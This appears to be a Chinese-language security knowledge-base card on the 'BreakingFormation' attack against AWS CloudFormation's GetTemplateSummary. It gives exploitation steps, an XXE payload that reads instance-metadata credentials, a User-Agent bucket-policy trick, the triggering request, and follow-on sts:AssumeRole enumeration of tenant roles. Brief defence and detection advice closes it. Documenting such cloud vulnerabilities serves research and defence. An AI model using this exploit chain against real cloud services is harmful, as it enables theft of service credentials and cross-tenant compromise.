---
id: cloud-cloud-iam-cloudformation-gettemplatesummary-templateurl-s3-xxe-imds-service-creds
title: CloudFormation GetTemplateSummary 的 TemplateURL 指向攻击者 S3 XML：服务内部 HttpClient 二次匿名拉取并解析触发 XXE，读 IMDS 取得服务内部账号凭据
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: cloudformation-templateurl-s3-xxe-imds-service-credential
tags:
- aws
- cloudformation
- xxe
- imds
- s3
- iam
- cloud-service-account
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1100
  verified_at: '2026-12-13T01:46:53+08:00'
  notes: 已对照原文3.1.3节BreakingFormation段与图11核对：TemplateURL指向攻击者S3 XML、桶ACL只放行User-Agent含HttpClient、带凭据请求失败后内部HttpClient二次匿名拉取并解析触发XXE、实体读169.254.169.254 IMDS取得CloudFormation服务内部账号角色凭据，均与图示步骤一致
url: /docs/cloud/cloud-iam/cloud-cloud-iam-cloudformation-gettemplatesummary-templateurl-s3-xxe-imds-service-creds/
draft: false
kb_aliases:
- BreakingFormation
- CloudFormation TemplateURL XXE
- GetTemplateSummary XXE
- S3 ACL User-Agent HttpClient
- 云服务内部账号凭据泄露
---

## 一句话结论

攻击者把带外部实体的 XML 放在自己的 S3 桶里，并将桶 ACL 设为只允许 `User-Agent` 含 `HttpClient` 的访问；随后以普通租户身份调用 `GetTemplateSummary`，把 `TemplateURL` 指向该对象。CloudFormation 服务先用自身服务角色带凭据拉取（被 ACL 拒绝），再改用**匿名 HttpClient** 重试拉取成功，并把返回的 XML 当作模板二次解析——XXE 在服务侧虚拟机上触发，实体请求 `http://169.254.169.254/...` 读出该 VM 的实例角色凭据。由于这只 VM 部署在 CloudFormation 服务自己的账号下，拿到的是**云服务内部账号凭据**，可进一步经服务角色托管关系代入任意租户授予 CloudFormation 的角色。

## 原理

- **二次拉取与解析**：`GetTemplateSummary(TemplateURL=...)` 的模板获取逻辑对同一 URL 发起两次请求——第一次携带服务角色凭据（S3 ACL 按 User-Agent 放行 `HttpClient` 之外全部拒绝，制造“带凭据失败”），第二次由内部 HttpClient 匿名请求成功拿到恶意 XML；服务随后解析这份“模板”，XML 外部实体被求值。
- **XXE 目标选 IMDS**：实体 `SYSTEM "http://169.254.169.254/..."` 去读实例元数据服务（IMDS），取回 VM 绑定的实例角色临时凭据（AccessKey/Secret/Token）。
- **为什么是“服务内部账号”**：该 VM 属于 CloudFormation 服务自身而非租户账号，因此凭据对应云服务内部账号——它以 IAM 身份代表云服务接受租户授权；凭据泄露后，可复用跨租户路径：以内部账号身份 `AssumeRole` 代入租户授予 CloudFormation 的角色，影响所有使用该服务的租户（危害取决于各租户对 CloudFormation 的授权），并可接管服务侧资源。
- **ACL 技巧的意义**：按 User-Agent 过滤保证只有服务内部的匿名 HttpClient 能读到 payload，普通带凭据的签名请求被拒，从而精确选择“会被二次解析”的那次响应。

## 触发条件

- 目标云（AWS）CloudFormation 的 `GetTemplateSummary` 在对应区域可被租户身份调用，且 `TemplateURL` 允许指向任意 HTTPS/S3 地址。
- 服务对模板 URL 存在“带凭据请求失败后匿名重试”的双请求逻辑（该漏洞版本行为）。
- 攻击者拥有一个可公读配置的 S3 桶/对象，并能设置含 User-Agent 条件的桶策略。
- 服务侧 VM 可访问 IMDS（v1/v2 按目标环境），且 XXE 未被解析器禁用。

## 利用步骤

1. 构造恶意 XML 模板：定义外部实体指向 `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>`（或 IMDSv2 先取 token 的路径），把实体值嵌入模板字段使其出现在解析结果/错误中。
2. 上传到自己的 S3 桶，设置桶策略只允许 `User-Agent` 含 `HttpClient` 的匿名 GET（拒绝其它来源，尤其带签名凭据的请求）。
3. 调用 `GetTemplateSummary`：`Action=GetTemplateSummary&TemplateURL=encode(https://<bucket>.s3.amazonaws.com/<obj>)`。
4. 观察返回：服务内部 HttpClient 二次拉取并解析，实体内容（IMDS 凭据）随解析结果/报错回显。
5. 用取得的内部账号凭据枚举可代入的租户角色（`sts:AssumeRole`），评估各租户对 CloudFormation 的授权面。

## PoC

```text
# 恶意模板（S3 对象）
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY my_name SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/CFNServiceRole">]>
<template><description>&my_name;</description></template>

# 桶策略：仅允许匿名 GET 且 User-Agent 含 HttpClient，其余 Deny

# 触发
POST https://cloudformation.us-east-1.amazonaws.com/
Action=GetTemplateSummary&Version=2010-05-15
&TemplateURL=https%3A%2F%2F<bucket>.s3.amazonaws.com%2Fmypoc
```

## 变体与关联

- 变体：同类“服务端拉取用户可控 URL 并二次解析”的云服务接口都可试 XXE/SSRF；IMDSv2 需先 PUT token 再带 `X-aws-ec2-metadata-token` 请求的链更复杂。
- 关联：云服务内部账号凭据的其它泄露面（Glue 类 Superglue、Lambda 表达式 platformCredentials）与“服务角色托管”跨租户代入路径见同目录其它卡。
- 边界：原文为第三方研究摘要（confidence medium），复用时需确认目标版本仍保留“带凭据失败→匿名重试”的双请求行为。

## 检测与防御

- 云服务侧：模板 URL 拉取不应存在“凭据请求失败后匿名重试”的降级；解析 XML 模板时禁用 DTD/外部实体；服务内部 VM 使用 IMDSv2 并限制角色权限。
- 租户侧：审查授予 CloudFormation 的角色信任与权限边界；对服务角色的 `AssumeRole` 加 SourceArn/SourceAccount 条件。
- 检测：桶策略中出现按 User-Agent 放行的异常规则；`GetTemplateSummary` 指向外部非官方模板源的调用；服务内部账号对租户角色的异常 AssumeRole。
